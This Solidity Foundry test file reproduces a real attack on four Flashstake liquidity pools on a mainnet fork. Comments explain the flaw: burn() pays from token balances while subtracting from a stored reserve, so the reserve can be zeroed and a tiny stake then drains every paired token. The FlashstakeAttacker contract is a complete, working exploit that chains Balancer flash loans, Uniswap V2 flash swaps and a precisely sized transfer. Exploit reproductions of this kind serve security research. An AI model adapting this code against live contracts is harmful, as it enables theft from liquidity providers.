// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : 1.362 WETH + 76.46 DAI + 305,331 AMP + 47,506 XIO (all the paired tokens of four Flashstake pools) and 171,555 FLASH net, ~2.35K USD; the attacker made 1.362 WETH + 76.46 DAI + 305,200 AMP + 47,435 XIO + 171,555 FLASH
// Attacker : https://etherscan.io/address/0x7732FEa01Aaeb93018E4297738B7574B7657f610
// Attack Contract : https://etherscan.io/address/0xE2585362747E56856AC76dfC72977eDCd143e158
// Vulnerable Contract : https://etherscan.io/address/0xC9fc5a6007c9801ebae1813D4D03208C4E85be44 (Pool FLASH/WETH)
// Attack Tx : https://etherscan.io/tx/0x6e8d131704b2e173831aa9ced11bd083ec13e030cb7669730b93406f134543fe

// @Info
// Vulnerable Contract Code : https://etherscan.io/address/0xC9fc5a6007c9801ebae1813D4D03208C4E85be44#code (Pool.burn, Pool.getAPYStake)
// The other three pools, same Pool code : 0x3E9cD70b91fB4C52075A3f2C0C5FE73B331f380D (FLASH/DAI),
//   0x3D32867c030f601e3bFE3A1c86aECbf98a9B9a61 (FLASH/AMP), 0x7aAa0bfC458bbd78A1e158Cf7501481005Eb337e (FLASH/XIO)
// FlashApp (the entry point of the pools) : https://etherscan.io/address/0xb0aeae6E204Bd95911EaD25263d7078954fb7fB0
// Victim : the liquidity providers of the four pools

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2136152398267871354
//
// Pool prices with two stored numbers, reserveFlashAmount and reserveAltAmount, but pays a liquidity withdrawal from
// its real token balances and then subtracts what it paid from the stored numbers:
//     function burn(address to) private lock ... {
//         uint256 balanceFLASH = IERC20(FLASH_TOKEN).balanceOf(address(this));     // includes FLASH sent in directly
//         amountFLASH = liquidity.mul(balanceFLASH) / totalSupply;
//         ...
//         calcNewReserveRemoveLiquidity(balanceFLASH, balanceALT);   // reserveFlashAmount -= FLASH actually paid
//     }
// FLASH transferred straight to the pool is in the balance but not in reserveFlashAmount. A liquidity provider who
// sends FLASH to the pool and then withdraws is paid a share of that FLASH too, and the whole payment is taken off
// reserveFlashAmount. With the transfer sized so that the payment equals reserveFlashAmount, the stored FLASH
// reserve becomes exactly 0 while reserveAltAmount still holds the other providers' tokens. The stake payout
//     getAPYStake(in) = in*fee*reserveAltAmount / (reserveFlashAmount*1000 + in*fee)
// with reserveFlashAmount == 0 is the whole reserveAltAmount for any input, so FlashProtocol.stake of 1e-6 FLASH for
// one second (8,710 wei of FLASH minted to the pool) pays out every paired token the pool holds.
//
// Per pool the attacker adds liquidity, transfers ceil(reserveFlash * totalSupply / ownLP) - balance FLASH to the
// pool, removes the liquidity (gets the FLASH back) and stakes. The FLASH comes from the first pool: a swap of WETH
// that takes 30/31 of its FLASH, and the WETH of that swap comes back with the stake payout. WETH and DAI are a
// Balancer flash loan (no fee); AMP and XIO are Uniswap V2 flash swaps repaid in kind out of the pools' payout.
//
// The PoC runs the same sequence from a fresh contract with the amounts computed from the fork state. The five token
// profits equal the amounts the attack tx sent to the attacker, to the wei.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IFlashstakePool is IERC20 {
    function reserveFlashAmount() external view returns (uint256);
    function reserveAltAmount() external view returns (uint256);
    function getLPFee() external view returns (uint256);
}

interface IFlashApp {
    function pools(address token) external view returns (address);
    function swap(uint256 altQuantity, address token, uint256 expectedOutput) external returns (uint256);
    function addLiquidityInPool(
        uint256 amountFLASH,
        uint256 amountALT,
        uint256 amountFLASHMin,
        uint256 amountALTMin,
        address token
    ) external;
    function removeLiquidityInPool(uint256 liquidity, address token) external;
}

interface IFlashProtocol {
    function stake(
        uint256 amountIn,
        uint256 expiry,
        address receiver,
        bytes calldata data
    ) external returns (uint256, uint256, bytes32);
}

interface IBalancerVault {
    function flashLoan(
        address recipient,
        address[] calldata tokens,
        uint256[] calldata amounts,
        bytes calldata userData
    ) external;
}

interface IUniswapV2Pair {
    function token0() external view returns (address);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

address constant FLASH = 0x20398aD62bb2D930646d45a6D4292baa0b860C1f;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant DAI = 0x6B175474E89094C44Da98b954EedeAC495271d0F;
address constant AMP = 0xfF20817765cB7f73d4bde2e66e067E58D11095C2;
address constant XIO = 0x0f7F961648aE6Db43C75663aC7E5414Eb79b5704;

contract Flashstake_exp is BaseTestWithBalanceLog {
    FlashstakeAttacker attackContract;

    function setUp() public {
        // The block before the attack tx (block 26677835).
        vm.createSelectFork("mainnet", 26_677_835 - 1);
        attackContract = new FlashstakeAttacker();
        attacker = address(attackContract);
        multiAssetLog = true;
        fundingTokens.push(WETH);
        fundingTokens.push(DAI);
        fundingTokens.push(AMP);
        fundingTokens.push(XIO);
        fundingTokens.push(FLASH);
        vm.label(FLASH, "FLASH");
        vm.label(WETH, "WETH");
        vm.label(DAI, "DAI");
        vm.label(AMP, "AMP");
        vm.label(XIO, "XIO");
        vm.label(0xb0aeae6E204Bd95911EaD25263d7078954fb7fB0, "FlashApp");
        vm.label(0x15EB0c763581329C921C8398556EcFf85Cc48275, "FlashProtocol");
        vm.label(0xC9fc5a6007c9801ebae1813D4D03208C4E85be44, "Pool_FLASH_WETH");
        vm.label(0x3E9cD70b91fB4C52075A3f2C0C5FE73B331f380D, "Pool_FLASH_DAI");
        vm.label(0x3D32867c030f601e3bFE3A1c86aECbf98a9B9a61, "Pool_FLASH_AMP");
        vm.label(0x7aAa0bfC458bbd78A1e158Cf7501481005Eb337e, "Pool_FLASH_XIO");
    }

    function testExploit() public balanceLog {
        attackContract.attack();

        uint256 weth = IERC20(WETH).balanceOf(address(attackContract));
        uint256 dai = IERC20(DAI).balanceOf(address(attackContract));
        uint256 amp = IERC20(AMP).balanceOf(address(attackContract));
        uint256 xio = IERC20(XIO).balanceOf(address(attackContract));
        uint256 flash = IERC20(FLASH).balanceOf(address(attackContract));
        emit log_named_decimal_uint("attacker WETH profit", weth, 18);
        emit log_named_decimal_uint("attacker DAI profit", dai, 18);
        emit log_named_decimal_uint("attacker AMP profit", amp, 18);
        emit log_named_decimal_uint("attacker XIO profit", xio, 18);
        emit log_named_decimal_uint("attacker FLASH profit", flash, 18);

        // The five Transfer logs to the attacker's address in the receipt of the attack tx.
        assertEq(weth, 1_361_981_547_048_134_992);
        assertEq(dai, 76_463_405_322_879_485_259);
        assertEq(amp, 305_200_299_357_180_537_909_124);
        assertEq(xio, 47_434_900_969_507_338_493_299);
        assertEq(flash, 171_555_555_222_239_036_482_829);

        // Every pool is left with no paired token and a stored FLASH reserve of the 8,710 wei the stake put in.
        address[4] memory tokens = [WETH, DAI, AMP, XIO];
        for (uint256 i = 0; i < 4; i++) {
            IFlashstakePool pool = IFlashstakePool(attackContract.APP().pools(tokens[i]));
            assertEq(IERC20(tokens[i]).balanceOf(address(pool)), 0);
            assertEq(pool.reserveAltAmount(), 0);
            assertEq(pool.reserveFlashAmount(), 8710);
        }
    }
}

contract FlashstakeAttacker {
    IFlashApp public constant APP = IFlashApp(0xb0aeae6E204Bd95911EaD25263d7078954fb7fB0);
    IFlashProtocol constant PROTOCOL = IFlashProtocol(0x15EB0c763581329C921C8398556EcFf85Cc48275);
    IBalancerVault constant BALANCER = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    IUniswapV2Pair constant AMP_WETH = IUniswapV2Pair(0x08650bb9dc722C9c8C62E79C2BAfA2d3fc5B3293); // Uniswap V2
    IUniswapV2Pair constant XIO_WETH = IUniswapV2Pair(0xE0cc5aFc0FF2c76183416Fb8d1a29f6799FB2cdF); // Uniswap V2

    uint256 stakeAmount = 1e12; // 1e-6 FLASH; one wei more per stake so the stake ids differ

    // The WETH that buys 30/31 of the WETH pool's FLASH: out = in*fee*rF / (rA*1000 + in*fee) = rF*30/31.
    function wethSwapAmount() internal view returns (uint256) {
        IFlashstakePool pool = IFlashstakePool(APP.pools(WETH));
        return pool.reserveAltAmount() * 30_000 / pool.getLPFee();
    }

    function attack() external {
        uint256 swapIn = wethSwapAmount();
        address[] memory tokens = new address[](2);
        uint256[] memory amounts = new uint256[](2);
        tokens[0] = DAI;
        tokens[1] = WETH;
        // What the pools take, plus the 2% margin the attack tx borrowed.
        amounts[0] = (IFlashstakePool(APP.pools(DAI)).reserveAltAmount() / 2 + 1) * 102 / 100;
        amounts[1] = (2 * swapIn + IFlashstakePool(APP.pools(WETH)).reserveAltAmount()) * 102 / 100;
        BALANCER.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata,
        bytes calldata
    ) external {
        require(msg.sender == address(BALANCER), "not vault");

        // WETH pool: buy most of its FLASH, then add liquidity equal to what is left (half of the LP supply).
        uint256 swapIn = wethSwapAmount();
        IERC20(WETH).approve(address(APP), swapIn);
        APP.swap(swapIn, WETH, 0);
        drain(WETH, 1);

        // DAI pool: add half of its reserves (a third of the LP supply).
        drain(DAI, 2);

        // AMP pool, and inside it the XIO pool, with the paired token flash-swapped from Uniswap V2.
        flashSwap(AMP_WETH, AMP, IFlashstakePool(APP.pools(AMP)).reserveAltAmount() / 7 + 1);

        IERC20(DAI).transfer(address(BALANCER), amounts[0]);
        IERC20(WETH).transfer(address(BALANCER), amounts[1]);
    }

    function flashSwap(IUniswapV2Pair pair, address token, uint256 amount) internal {
        if (pair.token0() == token) pair.swap(amount, 0, address(this), hex"00");
        else pair.swap(0, amount, address(this), hex"00");
    }

    function uniswapV2Call(address, uint256 amount0, uint256 amount1, bytes calldata) external {
        uint256 borrowed = amount0 + amount1;
        uint256 repay = borrowed * 1000 / 997 + 1;
        if (msg.sender == address(AMP_WETH)) {
            drain(AMP, 7); // a seventh of its reserves (an eighth of the LP supply)
            IERC20(AMP).transfer(msg.sender, repay);
            flashSwap(XIO_WETH, XIO, IFlashstakePool(APP.pools(XIO)).reserveAltAmount() / 2 + 1);
        } else {
            require(msg.sender == address(XIO_WETH), "not pair");
            drain(XIO, 2);
            IERC20(XIO).transfer(msg.sender, repay);
        }
    }

    // Add 1/divisor of the pool's reserves as liquidity, send FLASH to the pool, remove the liquidity, stake.
    function drain(address token, uint256 divisor) internal {
        IFlashstakePool pool = IFlashstakePool(APP.pools(token));

        uint256 addFlash = pool.reserveFlashAmount() / divisor;
        uint256 addAlt = divisor == 1 ? pool.reserveAltAmount() : pool.reserveAltAmount() / divisor + 1;
        IERC20(FLASH).approve(address(APP), addFlash);
        IERC20(token).approve(address(APP), addAlt);
        APP.addLiquidityInPool(addFlash, addAlt, 0, 0, token);

        // The transfer that makes burn() pay exactly reserveFlashAmount: lp * (balance + d) / totalSupply == reserve.
        uint256 lp = pool.balanceOf(address(this));
        uint256 target = (pool.reserveFlashAmount() * pool.totalSupply() + lp - 1) / lp;
        IERC20(FLASH).transfer(address(pool), target - IERC20(FLASH).balanceOf(address(pool)));
        pool.approve(address(APP), lp);
        APP.removeLiquidityInPool(lp, token);
        require(pool.reserveFlashAmount() == 0, "reserve not zeroed");

        // reserveFlashAmount is 0, so any stake is paid the whole reserveAltAmount.
        IERC20(FLASH).approve(address(PROTOCOL), stakeAmount);
        PROTOCOL.stake(stakeAmount, 1, address(APP), abi.encode(token, uint256(0)));
        stakeAmount++;
    }
}
